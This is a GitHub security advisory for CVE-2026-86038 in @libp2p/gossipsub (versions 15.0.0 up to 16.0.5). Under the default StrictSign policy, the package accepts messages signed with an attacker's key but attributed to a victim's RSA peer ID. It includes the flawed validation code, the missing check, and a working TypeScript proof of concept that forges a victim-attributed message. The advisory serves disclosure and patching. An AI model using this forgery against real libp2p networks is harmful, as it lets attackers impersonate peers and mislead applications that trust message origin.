---
id: "ghsa-c3gv-825q-fvmp"
title: "GHSA-c3gv-825q-fvmp: libp2p: Gossipsub StrictSign accepts attacker-signed messages as a victim RSA peer ID"
aliases:
  - "GHSA-c3gv-825q-fvmp"
  - "CVE-2026-86038"
order: 79739082
ghsa:
  id: "GHSA-c3gv-825q-fvmp"
  severity: "HIGH"
  published: "2026-09-17T17:29:31Z"
  modified: "2026-09-17T17:29:31Z"
  ecosystems:
    - "npm"
  packages:
    - "@libp2p/gossipsub"
  cwes:
    - "CWE-345"
    - "CWE-347"
---

# GHSA-c3gv-825q-fvmp: libp2p: Gossipsub StrictSign accepts attacker-signed messages as a victim RSA peer ID

| Field | Value |
| --- | --- |
| Advisory | GHSA-c3gv-825q-fvmp |
| Aliases | CVE-2026-86038 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:N` |
| Weaknesses | [CWE-345](https://cwe.mitre.org/data/definitions/345.html), [CWE-347](https://cwe.mitre.org/data/definitions/347.html) |
| Published | 2026-09-17T17:29:31Z |
| Modified | 2026-09-17T17:29:31Z |
| Reviewed by GitHub | 2026-09-17T17:29:31Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | @libp2p/gossipsub | introduced 15.0.0, fixed 16.0.5 |  |

## Details

##### Summary
`@libp2p/gossipsub` `StrictSign` validation does not bind a supplied message public key to the claimed `from` peer ID when `from` is an RSA-style peer ID that does not inline its public key. An attacker can set `from` to a victim RSA peer ID, sign the message with the attacker's own private key, include the attacker's public key in `msg.key`, and have the message accepted as a valid signed message from the victim.

##### Details
The vulnerable code is in `packages/gossipsub/src/utils/buildRawMessage.ts` inside `validateToRawMessage`.

When `msg.key` is present:

```ts
publicKey = publicKeyFromProtobuf(msg.key)
if (fromPeerId.publicKey !== undefined && !publicKey.equals(fromPeerId.publicKey)) {
  return { valid: false, error: ValidateError.InvalidPeerId }
}
```

For RSA peer IDs parsed from the wire `from` multihash, `fromPeerId.publicKey` is undefined because the RSA public key is not inlined in the peer ID. This means the key-to-`from` comparison is skipped. The code then verifies the signature with the attacker-supplied `msg.key` and returns a signed message whose `from` is the victim RSA peer ID.

The missing invariant is:

```ts
peerIdFromPublicKey(publicKey).equals(fromPeerId)
```

This check must be performed whenever a public key is supplied, including keyless peer ID representations such as RSA peer IDs.

`StrictSign` is the default gossipsub signature policy in `packages/gossipsub/src/gossipsub.ts`:

```ts
this.globalSignaturePolicy = opts.globalSignaturePolicy ?? StrictSign
```

Version tracing:

- `git blame` points the vulnerable `validateToRawMessage` block to `9a9b11fd44` (`fix!: remove pubsub (#3291)`), which introduced `packages/gossipsub/src/utils/buildRawMessage.ts`.
- That commit's `packages/gossipsub/package.json` still reports `14.1.1`, but the first `gossipsub-v*` release tag in this checkout that contains the vulnerable block is `gossipsub-v15.0.0`.


##### PoC

```ts
// TypeScript ESM PoC.
import { strict as assert } from 'node:assert'
import { generateKeyPair, publicKeyToProtobuf } from '@libp2p/crypto/keys'
import { StrictSign } from '@libp2p/gossipsub'
import { peerIdFromPrivateKey } from '@libp2p/peer-id'
import { concat as uint8ArrayConcat } from 'uint8arrays/concat'
import { fromString as uint8ArrayFromString } from 'uint8arrays/from-string'
import { RPC } from '../../packages/gossipsub/dist/src/message/rpc.js'
import { SignPrefix, validateToRawMessage } from '../../packages/gossipsub/dist/src/utils/buildRawMessage.js'

const label = 'gossipsub StrictSign RSA author spoof'

function seqno (n: bigint): Uint8Array {
  const out = new Uint8Array(8)
  new DataView(out.buffer).setBigUint64(0, n, false)
  return out
}

async function main (): Promise<void> {
  const attackerKey = await generateKeyPair('Ed25519')
  const victimRsaKey = await generateKeyPair('RSA', 512)
  const victim = peerIdFromPrivateKey(victimRsaKey)

  const msg: RPC.Message = {
    from: victim.toMultihash().bytes,
    data: uint8ArrayFromString('forged as victim RSA peer'),
    seqno: seqno(1n),
    topic: 'poc-topic',
    signature: undefined,
    key: undefined
  }

  // Sign the protobuf message that claims victim in `from`, using attacker's key.
  const bytes = uint8ArrayConcat([SignPrefix, RPC.Message.encode(msg)])
  msg.signature = await attackerKey.sign(bytes)
  msg.key = publicKeyToProtobuf(attackerKey.publicKey)

  const result = await validateToRawMessage(StrictSign, msg)

  if (!result.valid) {
    throw new Error(`expected forged message to validate, got ${result.error}`)
  }

  assert.equal(result.message.type, 'signed')
  assert.equal(result.message.from.equals(victim), true)
  assert.equal(result.message.key.equals(attackerKey.publicKey), true)

  console.log(`${label} reproduced`)
  console.log(`claimed victim RSA author: ${victim}`)
  console.log('signature verified with attacker-supplied key')
}

main().catch(err => {
  console.error(err)
  process.exitCode = 1
})
```
Expected output:

```text
gossipsub StrictSign RSA author spoof reproduced
claimed victim RSA author: QmcFsT6SHgxy1LXcUbz4aNSn9Wcj6JsJSMsSjB3ud1wT4f
signature verified with attacker-supplied key
```

##### Impact
Attackers can forge gossipsub messages attributed to arbitrary victim RSA peer IDs under the default `StrictSign` policy. Applications that trust `message.from` in topic validators, authorization logic, accounting, moderation, reputation, or audit logs can be misled into treating attacker-controlled data as if it was authored by the victim.

The forged message can also be considered valid by gossipsub's validation path and forwarded to peers, spreading the incorrect origin attribution through the pubsub mesh.

## References

- WEB: <https://github.com/libp2p/js-libp2p/security/advisories/GHSA-c3gv-825q-fvmp>
- WEB: <https://github.com/libp2p/js-libp2p/pull/3569>
- WEB: <https://github.com/libp2p/js-libp2p/commit/cec2b1f349d130065e561349a0336a239528267f>
- PACKAGE: <https://github.com/libp2p/js-libp2p>
- WEB: <https://github.com/libp2p/js-libp2p/releases/tag/gossipsub-v16.0.5>
